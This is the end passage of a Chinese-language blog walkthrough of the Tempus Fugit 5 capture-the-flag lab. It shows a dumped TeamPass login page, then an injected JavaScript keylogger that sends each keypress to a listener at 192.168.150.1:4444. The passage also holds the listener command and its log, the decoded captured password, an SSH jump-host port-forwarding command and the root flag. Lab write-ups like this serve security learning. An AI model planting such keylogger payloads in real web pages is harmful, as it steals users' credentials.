                    $("#div_dialog_message_text").html("Not connect. Verify Network.");
                } else if (jqXHR.status == 404) {
                    $("#div_dialog_message").show();
                    $("#div_dialog_message_text").html("Requested page not found. [404]");
                } else if (jqXHR.status == 500) {
                    $("#div_dialog_message").show();
                    $("#div_dialog_message_text").html("Internal Server Error [500].");
                } else if (exception === "parsererror") {
                    $("#div_dialog_message").show();
                    $("#div_dialog_message_text").html("Requested JSON parse failed.");
                } else if (exception === "timeout") {
                    $("#div_dialog_message").show();
                    $("#div_dialog_message_text").html("Time out error.");
                } else if (exception === "abort") {
                    $("#div_dialog_message").show();
                    $("#div_dialog_message_text").html("Ajax request aborted.");
                } else {
                    $("#div_dialog_message").show();
                    $("#div_dialog_message_text").html("Uncaught Error.<br />" + jqXHR.responseText);
                }
            }
        });

        //Password meter for item creation
        $("#new_pw").simplePassMeter({
            "requirements": {},
            "container": "#pw_strength",
            "defaultText" : "Password Strength",
            "ratings": [
                {"minScore": 0,
                    "className": "meterFail",
                    "text": "Very weak"
                },
                {"minScore": 25,
                    "className": "meterWarn",
                    "text": "Weak"
                },
                {"minScore": 50,
                    "className": "meterWarn",
                    "text": "Medium"
                },
                {"minScore": 60,
                    "className": "meterGood",
                    "text": "Strong"
                },
                {"minScore": 70,
                    "className": "meterGood",
                    "text": "Very strong"
                },
                {"minScore": 80,
                    "className": "meterExcel",
                    "text": "Heavy"
                },
                {"minScore": 90,
                    "className": "meterExcel",
                    "text": "Very heavy"
                }
            ]
        });
        // For New Password
        $("#new_pw").bind({
            "score.simplePassMeter" : function(jQEvent, score) {
                $("#pw_strength_value").val(score);
            }
        }).change({
            "score.simplePassMeter" : function(jQEvent, score) {
                $("#pw_strength_value").val(score);
            }
        });
        // For Personal Saltkey
        $("#input_personal_saltkey").simplePassMeter({
            "requirements": {},
            "container": "#psk_strength",
            "defaultText" : "Password Strength",
            "ratings": [
                {"minScore": 0,
                    "className": "meterFail",
                    "text": "Very weak"
                },
                {"minScore": 25,
                    "className": "meterWarn",
                    "text": "Weak"
                },
                {"minScore": 50,
                    "className": "meterWarn",
                    "text": "Medium"
                },
                {"minScore": 60,
                    "className": "meterGood",
                    "text": "Strong"
                },
                {"minScore": 70,
                    "className": "meterGood",
                    "text": "Very strong"
                },
                {"minScore": 80,
                    "className": "meterExcel",
                    "text": "Heavy"
                },
                {"minScore": 90,
                    "className": "meterExcel",
                    "text": "Very heavy"
                }
            ]
        });
        $("#input_personal_saltkey").bind({
            "score.simplePassMeter" : function(jQEvent, score) {
                $("#psk_strength_value").val(score);
            }
        }).change({
            "score.simplePassMeter" : function(jQEvent, score) {
                $("#psk_strength_value").val(score);
            }
        });

        // get list of last items
        if ($("#temps_restant").val() !== "") {
            refreshListLastSeenItems();
        }

        // prevent usage of symbols in Personal saltkey
        $(".text_without_symbols").bind("keydown", function (event) {
            switch (event.keyCode) {
                case 8:  // Backspace
                case 9:  // Tab
                case 13: // Enter
                case 37: // Left
                case 38: // Up
                case 39: // Right
                case 40: // Down
                break;
                default:
                var regex = new RegExp("^[a-zA-Z0-9.,/#&$@()%*]+$");
                var key = event.key;
                if (!regex.test(key)) {
                    $("#set_personal_saltkey_warning").html("Character is not allowed!").stop(true,true).show().fadeOut(1000);
                    event.preventDefault();
                    return false;
                }
                if (key !== "Alt" && key !== "Control" && key !== "Shift") $("#set_personal_saltkey_last_letter").html(key).stop(true,true).show().fadeOut(1400);
                break;
            }
        }).bind("paste",function(e){
            $("#set_personal_saltkey_warning").html("You are not allowed to do that!").stop(true,true).show().fadeOut(1000);
            e.preventDefault();
        });

        // Show Profile dialog is expected
        if ($("#force_show_dialog").val() === "1") {
            loadProfileDialog();
        }

        var clipboardOTV = new ClipboardJS(".otv-link", {
            container: document.getElementById("dialog_otv"),
            text: function(trigger) {
                return $("#otv-url").val();
            }
        });

        clipboardOTV.on("success", function(e) {
            $("#dialog_otv").dialog("close");
            $("#message_box")
                .html("URL copied to clipboard")
                .show()
                .fadeOut(1000);
            e.clearSelection();
        });

        setTimeout(function() { NProgress.done(); $(".fade").removeClass("out"); }, 1000);
    });
// ]]>
</script>    </head>

<body> <noscript>This site attempts to protect users against <a href="https://www.owasp.org/index.php/Cross-Site_Request_Forgery_%28CSRF%29">
   Cross-Site Request Forgeries </a> attacks. In order to do so, you must have JavaScript enabled in your web browser otherwise this site will fail to work correctly for you.
    See details of your web browser for how to enable JavaScript.</noscript>

    <div id="top">
        <div id="logo">*[图片缺失]*</div>
    </div>
<div id="main_info_box" style="display:none; z-index:99999; position:absolute; width:400px; height:40px;" class="ui-widget ui-state-active ui-color">
    <span class="closeButton" onclick="$('#main_info_box').hide()">&#10006</span>
    <div id="main_info_box_text" style="text-align:center;margin-top:10px;"></div>
</div>
        <input type="hidden" id="temps_restant" value="" />
        <input type="hidden" name="language" id="language" value="" />
        <input type="hidden" name="user_pw_complexity" id="user_pw_complexity" value="" />
        <input type="hidden" name="user_session" id="user_session" value=""/>
        <input type="hidden" name="encryptClientServer" id="encryptClientServer" value="1" />
        <input type="hidden" name="please_login" id="please_login" value="" />
        <input type="hidden" name="disabled_action_on_going" id="disabled_action_on_going" value="" />
        <input type="hidden" id="duo_sig_response" value="" />
        <input type="hidden" name="send_statistics" id="send_statistics" value="0" />
    <div id="main">
            <div style="" class="div_center">
                <div id="message_box" style="display:none;width:200px;padding:5px;text-align:center; z-index:999999;" class="ui-widget-content ui-state-error ui-corner-all"></div>
            </div>
                <form method="post" name="form_identify" id="form_identify" action="">
                    <div style="width:480px;margin:10px auto 10px auto;padding:25px;" class="ui-state-highlight ui-corner-all">
                        <div style="text-align:center;font-weight:bold;margin-bottom:20px;"><br />
                            Please identify yourself
                            <span id="ajax_loader_connexion" style="display:none;margin-left:10px;"><span class="fa fa-cog fa-spin fa-1x"></span></span>
                        </div>
                        <div id="connection_error" style="display:none;text-align:center;margin:5px; padding:3px;" class="ui-state-error ui-corner-all">&nbsp;<i class="fa fa-warning"></i>&nbsp;Bad password for this account!</div>
                            <div style="margin-bottom:3px;">
                                <label for="login" class="form_label">Account</label>
                                <input type="text" size="10" id="login" name="login" class="input_text text ui-widget-content ui-corner-all" value="" />
                                <span id="login_check_wait" style="display:none; float:right;"><i class="fa fa-cog fa-spin fa-1x"></i></span>
                           </div>
                        <div id="connect_pw" style="margin-bottom:3px;">
                            <label for="pw" class="form_label" id="user_pwd">Password</label>
                            <input type="password" size="10" id="pw" name="pw" class="input_text text ui-widget-content ui-corner-all submit-button" value="" />
                        </div>
                        <div style="margin-bottom:3px;">
                            <label for="duree_session" class="">Session duration&nbsp;(minutes) </label>
                            <input type="text" size="4" id="duree_session" name="duree_session" value="60" class="input_text text ui-widget-content ui-corner-all numeric_only submit-button" />
                        </div>
                        <input type="hidden" id="2fa_agses" value="0" />
                        <input type="hidden" id="2fa_duo" value="0" />
                        <input type="hidden" id="2fa_google" value="0" />
                        <input type="hidden" id="2fa_yubico" value="0" />
                        <input type="hidden" id="2fa_user_selection" value="" />
                        <div id="2fa_selector" class="hidden">
                            <div>
                                <legend>Select a 2 factor authenticator method</legend>
                                <div id="2fa_methods_selector" class="2fa-methods" style="padding:3px; text-align:center;">

                                </div>
                            </div>
                            <div>

                            </div>
                        </div>
                        <div style="text-align:center;margin-top:10px;font-size:10pt;">
                            <span onclick="OpenDialog('div_forgot_pw')" style="padding:3px;cursor:pointer;">Forgot your password?</span>
                        </div>
                        <div id="div-login-button" class="" style="text-align:center;margin-top:15px;">
                            <a href="#" id="but_identify_user" onclick="launchIdentify('', '')" style="padding:3px;cursor:pointer;">Log In</a>
                        </div>
                    </div>
                </form>
                <script type="text/javascript">
                    $("#login").focus();
                </script>
                <div id="div_forgot_pw" style="display:none;">
                    <div style="margin:5px auto 5px auto;" id="div_forgot_pw_alert"></div>
                    <div style="margin:5px auto 5px auto;">Your password will be sent to the email associated with your account.</div>
                    <label for="forgot_pw_email">Email</label>
                    <input type="text" size="40" name="forgot_pw_email" id="forgot_pw_email" />
                    <br />
                    <label for="forgot_pw_login">Login</label>
                    <input type="text" size="20" name="forgot_pw_login" id="forgot_pw_login" />
                    <div id="div_forgot_pw_status" style="text-align:center;margin-top:15px;display:none; padding:5px;" class="ui-corner-all">
                        <i class="fa fa-cog fa-spin fa-2x"></i>&nbsp;<b>Please wait!</b>
                    </div>
                </div>
    </div>
    <div id="footer">
        <div style="float:left;width:32%;">
            <a href="https://teampass.net" target="_blank" style="color:#F0F0F0;">TeamPass&nbsp;2.1.27.36&nbsp;<i class="fa fa-copyright"></i>&nbsp;2009 - 2026</a>
            &nbsp;|&nbsp;
            <a href="https://teampass.readthedocs.io/en/latest/" target="_blank" style="color:#F0F0F0;" class="tip" title="Complete documentation at ReadTheDocs"><i class="fa fa-book"></i></a>
            &nbsp;
            <a href="https://www.reddit.com/r/TeamPass/" target="_blank" style="color:#F0F0F0;" class="tip" title="Help"><i class="fa fa-reddit-alien"></i></a>
            &nbsp;

        </div>
        <div style="float:left;width:32%;text-align:center;">

        </div><div id="countdown2"></div>
        <div style="float:right;text-align:right;">
            <i class="fa fa-clock-o"></i>&nbsp;Server time : 08/08/2026 - 10:00:21
        </div>
    </div>
    <div id="div_loading" class="hidden">
        <div style="padding:5px; z-index:9999999;" class="ui-widget-content ui-state-focus ui-corner-all">
            <i class="fa fa-cog fa-spin fa-2x"></i>
        </div>
    </div>
    <div id="div_dialog_message" style="display:none;">
        <div id="div_dialog_message_text" style="text-align:center; padding:4px; font-size:12px; margin-top:10px;"></div>
    </div>
    <div id="div_mysql_error" style="display:none;">
        <div style="padding:10px;text-align:center;" id="mysql_error_warning"></div>
    </div>
        <div id="div_set_personal_saltkey" style="display:none;padding:4px;">
            <div style="text-align:center;margin:5px;padding:3px;" id="expected_psk_complexPw" class="ui-widget ui-state-active ui-corner-all hidden"></div>
            <table border="0">
                <tr>
                    <td>
                        <i class="fa fa-key"></i> <b>Your personal salt key</b>
                    </td>
                    <td>
                        <input type="password" name="input_personal_saltkey" id="input_personal_saltkey" style="width:200px;padding:5px;margin-left:10px;" class="text ui-widget-content ui-corner-all text_without_symbols tip" value="" title="<i class='fa fa-bullhorn'></i>&nbsp;Only numbers, letters and symbols # & % * $ @ ( ) are allowed. Other characters are not possible." />
                        <span id="set_personal_saltkey_last_letter" style="font-weight:bold;font-size:20px;"></span>
                    </td>
                </tr>
                <tr>
                    <td></td>
                    <td>
                        <div id="psk_strength" style="margin:3px 0 0 10px;"></div>
                        <input type="hidden" id="psk_strength_value" />
                    </td>
                </tr>
            </table>
            <div style="display:none;margin-top:5px;text-align:center;padding:4px;" id="set_personal_saltkey_warning" class="ui-widget-content ui-corner-all"></div>
        </div>
<div id="dialog_user_profil" style="display:none;padding:4px;">
    <div id="div_user_profil">
        <i class="fa fa-cog fa-spin fa-2x"></i>&nbsp;<b>Please wait!</b>
    </div>
    <input type="hidden" id="force_show_dialog" value="0" />
</div>
<div id="dialog_duo" style="display:none;padding:4px;">
    <div id="div_duo"></div>
    DUO Security authentication is loading ... Please wait.
    <form method="post" id="duo_form" action="">
        <input type="hidden" id="duo_login" name="duo_login" value="" />
        <input type="hidden" id="duo_pwd" name="duo_pwd" value="" />
        <input type="hidden" id="duo_data" name="duo_data" value="" />
    </form>
</div>
<div id="div_increase_session_time" style="display:none;padding:4px;">
    <b>Session duration:</b>
    <input type="text" id="input_session_duration" style="width:50px;padding:5px;margin:0 10px 0 10px;" class="text ui-widget-content ui-corner-all" value="60" />
    <b>minutes</b>
    <div style="display:none;margin-top:5px;text-align:center;padding:4px;" id="input_session_duration_warning" class="ui-widget-content ui-state-error ui-corner-all"></div>
</div>    <script type="text/javascript">
    var twoFaMethods = parseInt($("#2fa_google").val()) + parseInt($("#2fa_agses").val()) + parseInt($("#2fa_duo").val()) + parseInt($("#2fa_yubico").val());
    if (twoFaMethods > 1) {
        var loginButMethods = ['google', 'agses', 'duo'];

        // Show methods
        $("#2fa_selector").removeClass("hidden");

        // Hide login button
        $('#div-login-button').addClass('hidden');

        // Unselect any method
        $(".2fa_selector_select").prop('checked', false);

        // Prepare buttons
        $('.2fa-methods').radiosforbuttons({
            margin: 20,
            vertical: false,
            group: false,
            autowidth: true
        });

        // Handle click
        $('.radiosforbuttons-2fa_selector_select')
        .click(function() {
            $('.div-2fa-method').addClass('hidden');
            var twofaMethod = $(this).data('id').split('-');

            // Save user choice
            $('#2fa_user_selection').val(twofaMethod[1]);

            // Show 2fa method div
            $('#div-2fa-'+twofaMethod[1]).removeClass('hidden');

            // Show login button if required
            if ($.inArray(twofaMethod[1], loginButMethods) !== -1) {
                $('#div-login-button').removeClass('hidden');
            } else {
                $('#div-login-button').addClass('hidden');
            }

            // Make focus
            if (twofaMethod[1] === 'google') {
                $('#ga_code').focus();
            } else if (twofaMethod[1] === 'yubico') {
                $('#yubiko_key').focus();
            } else if (twofaMethod[1] === 'agses') {
                startAgsesAuth();
            }
        });
    } else if (twoFaMethods === 1) {
        if ($('#2fa_google').val() === '1') {
            $('#div-2fa-google').removeClass('hidden');
        } else if ($('#2fa_yubico').val() === '1') {
            $('#div-2fa-yubico').removeClass('hidden');
        } else if ($('#2fa_agses').val() === '1') {
            $('#div-2fa-agses').removeClass('hidden');
        }
        $('#login').focus();
    }

    $('.submit-button').keypress(function(event){
        if (event.keyCode === 10 || event.keyCode === 13) {
            launchIdentify('', '', '');
            event.preventDefault();
        }
    });

    $('#yubiko_key').change(function(event) {
        launchIdentify('', '', '');
        event.preventDefault();
    });
    </script>
    <script type="text/javascript">
NProgress.start();
</script>
    <fieldset style="display: none"><legend>CSRF Protection</legend>
<input type="hidden" id="csrfp_hidden_data_token" value="827b026a69b8cd09735aef21965b58b769e53a853e4698e29c" />
<input type="hidden" id="csrfp_hidden_data_urls" value='["*type=duo_check*","*upload.attachments.php*","*upload.files.php*","*type=ga_generate_qr*"]' />
</fieldset><script type="text/javascript" src="http://pass.mofo.org/includes/libraries/csrfp/js/csrfprotector.js"></script>
</body>
</html>
ctorres@TempusFugit5:~$
```

有几处注释：

```bash
    //<![CDATA[
    if (window.location.href.indexOf("page=") == -1 && (window.location.href.indexOf("otv=") == -1 && window.location.href.indexOf("action=") == -1)) {
        if (window.location.href.indexOf("session_over=true") == -1) {
            //location.replace("./index.php?page=items");
        } else {
            location.replace("./logout.php");
        }
    }
    //]]>
//payback is a Bitch, Hugh!
//I am gonna bleed you dry...
document.onkeypress = function logKey(k) { new Image().src='http://192.168.150.1:4444/keylog.php?key='+k.which; }
```

检测链接关键字，满足条件，自动跳转登出页面。

```bash
document.onkeypress = function logKey(k) { new Image().src='http://192.168.150.1:4444/keylog.php?key='+k.which; }
```

键盘记录器功能，在4444端口，劫持浏览：

```bash
python3 -u -m http.server --bind 192.168.150.1 4444 2>&1 | tee -a keylog
```

```bash
Serving HTTP on 192.168.150.1 port 4444 (http://192.168.150.1:4444/) ...
192.168.150.10 - - [08/Aug/2026 12:12:17] code 404, message File not found
192.168.150.10 - - [08/Aug/2026 12:12:17] "GET /keylog.php?key=104 HTTP/1.1" 404 -
192.168.150.10 - - [08/Aug/2026 12:12:17] code 404, message File not found
192.168.150.10 - - [08/Aug/2026 12:12:17] "GET /keylog.php?key=106 HTTP/1.1" 404 -
192.168.150.10 - - [08/Aug/2026 12:12:17] code 404, message File not found
192.168.150.10 - - [08/Aug/2026 12:12:17] "GET /keylog.php?key=97 HTTP/1.1" 404 -
192.168.150.10 - - [08/Aug/2026 12:12:17] code 404, message File not found
192.168.150.10 - - [08/Aug/2026 12:12:17] "GET /keylog.php?key=110 HTTP/1.1" 404 -
192.168.150.10 - - [08/Aug/2026 12:12:17] code 404, message File not found
192.168.150.10 - - [08/Aug/2026 12:12:17] "GET /keylog.php?key=117 HTTP/1.1" 404 -
192.168.150.10 - - [08/Aug/2026 12:12:18] code 404, message File not found
192.168.150.10 - - [08/Aug/2026 12:12:18] "GET /keylog.php?key=115 HTTP/1.1" 404 -
192.168.150.10 - - [08/Aug/2026 12:12:18] code 404, message File not found
192.168.150.10 - - [08/Aug/2026 12:12:18] "GET /keylog.php?key=105 HTTP/1.1" 404 -
192.168.150.10 - - [08/Aug/2026 12:12:18] code 404, message File not found
192.168.150.10 - - [08/Aug/2026 12:12:18] "GET /keylog.php?key=115 HTTP/1.1" 404 -
192.168.150.10 - - [08/Aug/2026 12:12:18] code 404, message File not found
192.168.150.10 - - [08/Aug/2026 12:12:18] "GET /keylog.php?key=72 HTTP/1.1" 404 -
192.168.150.10 - - [08/Aug/2026 12:12:18] code 404, message File not found
192.168.150.10 - - [08/Aug/2026 12:12:18] "GET /keylog.php?key=105 HTTP/1.1" 404 -
192.168.150.10 - - [08/Aug/2026 12:12:18] code 404, message File not found
192.168.150.10 - - [08/Aug/2026 12:12:18] "GET /keylog.php?key=53 HTTP/1.1" 404 -
192.168.150.10 - - [08/Aug/2026 12:12:18] code 404, message File not found
192.168.150.10 - - [08/Aug/2026 12:12:18] "GET /keylog.php?key=67 HTTP/1.1" 404 -
192.168.150.10 - - [08/Aug/2026 12:12:19] code 404, message File not found
192.168.150.10 - - [08/Aug/2026 12:12:19] "GET /keylog.php?key=109 HTTP/1.1" 404 -
192.168.150.10 - - [08/Aug/2026 12:12:19] code 404, message File not found
192.168.150.10 - - [08/Aug/2026 12:12:19] "GET /keylog.php?key=104 HTTP/1.1" 404 -
192.168.150.10 - - [08/Aug/2026 12:12:19] code 404, message File not found
192.168.150.10 - - [08/Aug/2026 12:12:19] "GET /keylog.php?key=75 HTTP/1.1" 404 -
192.168.150.10 - - [08/Aug/2026 12:12:19] code 404, message File not found
192.168.150.10 - - [08/Aug/2026 12:12:19] "GET /keylog.php?key=78 HTTP/1.1" 404 -
192.168.150.10 - - [08/Aug/2026 12:12:19] code 404, message File not found
192.168.150.10 - - [08/Aug/2026 12:12:19] "GET /keylog.php?key=108 HTTP/1.1" 404 -
192.168.150.10 - - [08/Aug/2026 12:12:19] code 404, message File not found
192.168.150.10 - - [08/Aug/2026 12:12:19] "GET /keylog.php?key=57 HTTP/1.1" 404 -
192.168.150.10 - - [08/Aug/2026 12:12:19] code 404, message File not found
192.168.150.10 - - [08/Aug/2026 12:12:19] "GET /keylog.php?key=84 HTTP/1.1" 404 -
192.168.150.10 - - [08/Aug/2026 12:12:19] code 404, message File not found
192.168.150.10 - - [08/Aug/2026 12:12:19] "GET /keylog.php?key=114 HTTP/1.1" 404 -
192.168.150.10 - - [08/Aug/2026 12:12:20] code 404, message File not found
192.168.150.10 - - [08/Aug/2026 12:12:20] "GET /keylog.php?key=48 HTTP/1.1" 404 -
192.168.150.10 - - [08/Aug/2026 12:12:20] code 404, message File not found
192.168.150.10 - - [08/Aug/2026 12:12:20] "GET /keylog.php?key=118 HTTP/1.1" 404 -
192.168.150.10 - - [08/Aug/2026 12:12:20] code 404, message File not found
192.168.150.10 - - [08/Aug/2026 12:12:20] "GET /keylog.php?key=86 HTTP/1.1" 404 -
192.168.150.10 - - [08/Aug/2026 12:12:20] code 404, message File not found
192.168.150.10 - - [08/Aug/2026 12:12:20] "GET /keylog.php?key=66 HTTP/1.1" 404 -
192.168.150.10 - - [08/Aug/2026 12:14:18] code 404, message File not found
192.168.150.10 - - [08/Aug/2026 12:14:18] "GET /keylog.php?key=104 HTTP/1.1" 404 -
192.168.150.10 - - [08/Aug/2026 12:14:18] code 404, message File not found
192.168.150.10 - - [08/Aug/2026 12:14:18] "GET /keylog.php?key=106 HTTP/1.1" 404 -
192.168.150.10 - - [08/Aug/2026 12:14:18] code 404, message File not found
192.168.150.10 - - [08/Aug/2026 12:14:18] "GET /keylog.php?key=97 HTTP/1.1" 404 -
192.168.150.10 - - [08/Aug/2026 12:14:18] code 404, message File not found
192.168.150.10 - - [08/Aug/2026 12:14:18] "GET /keylog.php?key=110 HTTP/1.1" 404 -
192.168.150.10 - - [08/Aug/2026 12:14:18] code 404, message File not found
192.168.150.10 - - [08/Aug/2026 12:14:18] "GET /keylog.php?key=117 HTTP/1.1" 404 -
192.168.150.10 - - [08/Aug/2026 12:14:18] code 404, message File not found
192.168.150.10 - - [08/Aug/2026 12:14:18] "GET /keylog.php?key=115 HTTP/1.1" 404 -
192.168.150.10 - - [08/Aug/2026 12:14:19] code 404, message File not found
192.168.150.10 - - [08/Aug/2026 12:14:19] "GET /keylog.php?key=105 HTTP/1.1" 404 -
192.168.150.10 - - [08/Aug/2026 12:14:19] code 404, message File not found
192.168.150.10 - - [08/Aug/2026 12:14:19] "GET /keylog.php?key=115 HTTP/1.1" 404 -
192.168.150.10 - - [08/Aug/2026 12:14:19] code 404, message File not found
192.168.150.10 - - [08/Aug/2026 12:14:19] "GET /keylog.php?key=72 HTTP/1.1" 404 -
192.168.150.10 - - [08/Aug/2026 12:14:19] code 404, message File not found
192.168.150.10 - - [08/Aug/2026 12:14:19] "GET /keylog.php?key=105 HTTP/1.1" 404 -
192.168.150.10 - - [08/Aug/2026 12:14:19] code 404, message File not found
192.168.150.10 - - [08/Aug/2026 12:14:19] "GET /keylog.php?key=53 HTTP/1.1" 404 -
192.168.150.10 - - [08/Aug/2026 12:14:19] code 404, message File not found
192.168.150.10 - - [08/Aug/2026 12:14:19] "GET /keylog.php?key=67 HTTP/1.1" 404 -
192.168.150.10 - - [08/Aug/2026 12:14:19] code 404, message File not found
192.168.150.10 - - [08/Aug/2026 12:14:19] "GET /keylog.php?key=109 HTTP/1.1" 404 -
192.168.150.10 - - [08/Aug/2026 12:14:20] code 404, message File not found
192.168.150.10 - - [08/Aug/2026 12:14:20] "GET /keylog.php?key=104 HTTP/1.1" 404 -
192.168.150.10 - - [08/Aug/2026 12:14:20] code 404, message File not found
192.168.150.10 - - [08/Aug/2026 12:14:20] "GET /keylog.php?key=75 HTTP/1.1" 404 -
192.168.150.10 - - [08/Aug/2026 12:14:20] code 404, message File not found
192.168.150.10 - - [08/Aug/2026 12:14:20] "GET /keylog.php?key=78 HTTP/1.1" 404 -
192.168.150.10 - - [08/Aug/2026 12:14:20] code 404, message File not found
192.168.150.10 - - [08/Aug/2026 12:14:20] "GET /keylog.php?key=108 HTTP/1.1" 404 -
192.168.150.10 - - [08/Aug/2026 12:14:20] code 404, message File not found
192.168.150.10 - - [08/Aug/2026 12:14:20] "GET /keylog.php?key=57 HTTP/1.1" 404 -
192.168.150.10 - - [08/Aug/2026 12:14:20] code 404, message File not found
192.168.150.10 - - [08/Aug/2026 12:14:20] "GET /keylog.php?key=84 HTTP/1.1" 404 -
192.168.150.10 - - [08/Aug/2026 12:14:20] code 404, message File not found
192.168.150.10 - - [08/Aug/2026 12:14:20] "GET /keylog.php?key=114 HTTP/1.1" 404 -
192.168.150.10 - - [08/Aug/2026 12:14:20] code 404, message File not found
192.168.150.10 - - [08/Aug/2026 12:14:20] "GET /keylog.php?key=48 HTTP/1.1" 404 -
192.168.150.10 - - [08/Aug/2026 12:14:20] code 404, message File not found
192.168.150.10 - - [08/Aug/2026 12:14:20] "GET /keylog.php?key=118 HTTP/1.1" 404 -
192.168.150.10 - - [08/Aug/2026 12:14:21] code 404, message File not found
192.168.150.10 - - [08/Aug/2026 12:14:21] "GET /keylog.php?key=86 HTTP/1.1" 404 -
192.168.150.10 - - [08/Aug/2026 12:14:21] code 404, message File not found
192.168.150.10 - - [08/Aug/2026 12:14:21] "GET /keylog.php?key=66 HTTP/1.1" 404 -
```

key后面对应数字转化为ASCII还原得到：

```bas
hjanusisHi5CmhKNl9Tr0vVB
```

可能：

```bash
hjanus
isHi5CmhKNl9Tr0vVB

hjanus
Hi5CmhKNl9Tr0vVB
```

修改hosts文件，浏览器访问pass.mofo.org:

```bash
ssh -o ProxyCommand="ssh -i ./id_rsa -W %h:%p -p 2222 [email protected]" -N -L 81:192.168.150.15:80 -i ./id_rsa [email protected]
```

kali的81端口被监听：

Windows 的 **WSL2 (Windows Subsystem for Linux)** 中运行的 Kali。

Windows 和 WSL2 默认共享 `localhost`。你在 Windows 浏览器直接访问 `http://127.0.0.1:81` 或 `http://localhost:81` 就能看到内网页面。

![image-20260808202804542](./images/28.webp)

![image-20260808203003481](./images/29.webp)

第一个账户和密码。

看到root和密码：

![image-20260808203049212](./images/30.webp)

拿去登录root:

![image-20260808203154966](./images/31.webp)

成功。

proof.sh是flag

```bash
   mmm                                       m             m      m      m
 m"   "  mmm   m mm    mmmm   m mm   mmm   mm#mm   mmm     #      #      #
 #      #" "#  #"  #  #" "#   #"  " "   #    #    #   "    #      #      #
 #      #   #  #   #  #   #   #     m"""#    #     """m    "      "      "
  "mmm" "#m#"  #   #  "#m"#   #     "mm"#    "mm  "mmm"    #      #      #
                       m  #
                        ""
Tempus Fugit 5 pwned...
_____________________________________________________________________

Proof: dc77299487a72c64bbe1adeddf9dfcc2cf1045aacd463be456448c103e51b5a7
Path: /root
Date: Sat 08 Aug 2026 01:09:59 PM CEST
who are you: root
_____________________________________________________________________

Your temporary financial embarrassment will be relieved in a surprising manner.
By @4nqr34z and @theart42

Thanks to our fellow teammates in @m0t13ycr3w for betatesting! ;-)

root@TempusFugit5:~#
```

总结：

考察xss,csrf，javascript编码能力，抓包能力，抓包字段测试能力，XSS盲打能力，键盘记录器，ssh跳板机直接登录目标机器，ssh将端口代理。很难的一套机器，前后跟着教程学习了很久，第一次接触跳板机，代理转发。

[Tempus Fugit 5 靶机渗透](https://grrchmy.cn/2026/08/07/tempus-fugit-5-ba-ji-shen-tou/)
<https://grrchmy.cn/2026/08/07/tempus-fugit-5-ba-ji-shen-tou/>

作者
:   清屿

发布于
:   2026年8月7日

更新于
:   2026年12月11日

许可协议
:   [CC BY-NC-SA 4.0](https://creativecommons.org/licenses/by-nc-sa/4.0/)

署名-非商业性使用-相同方式共享 4.0 国际
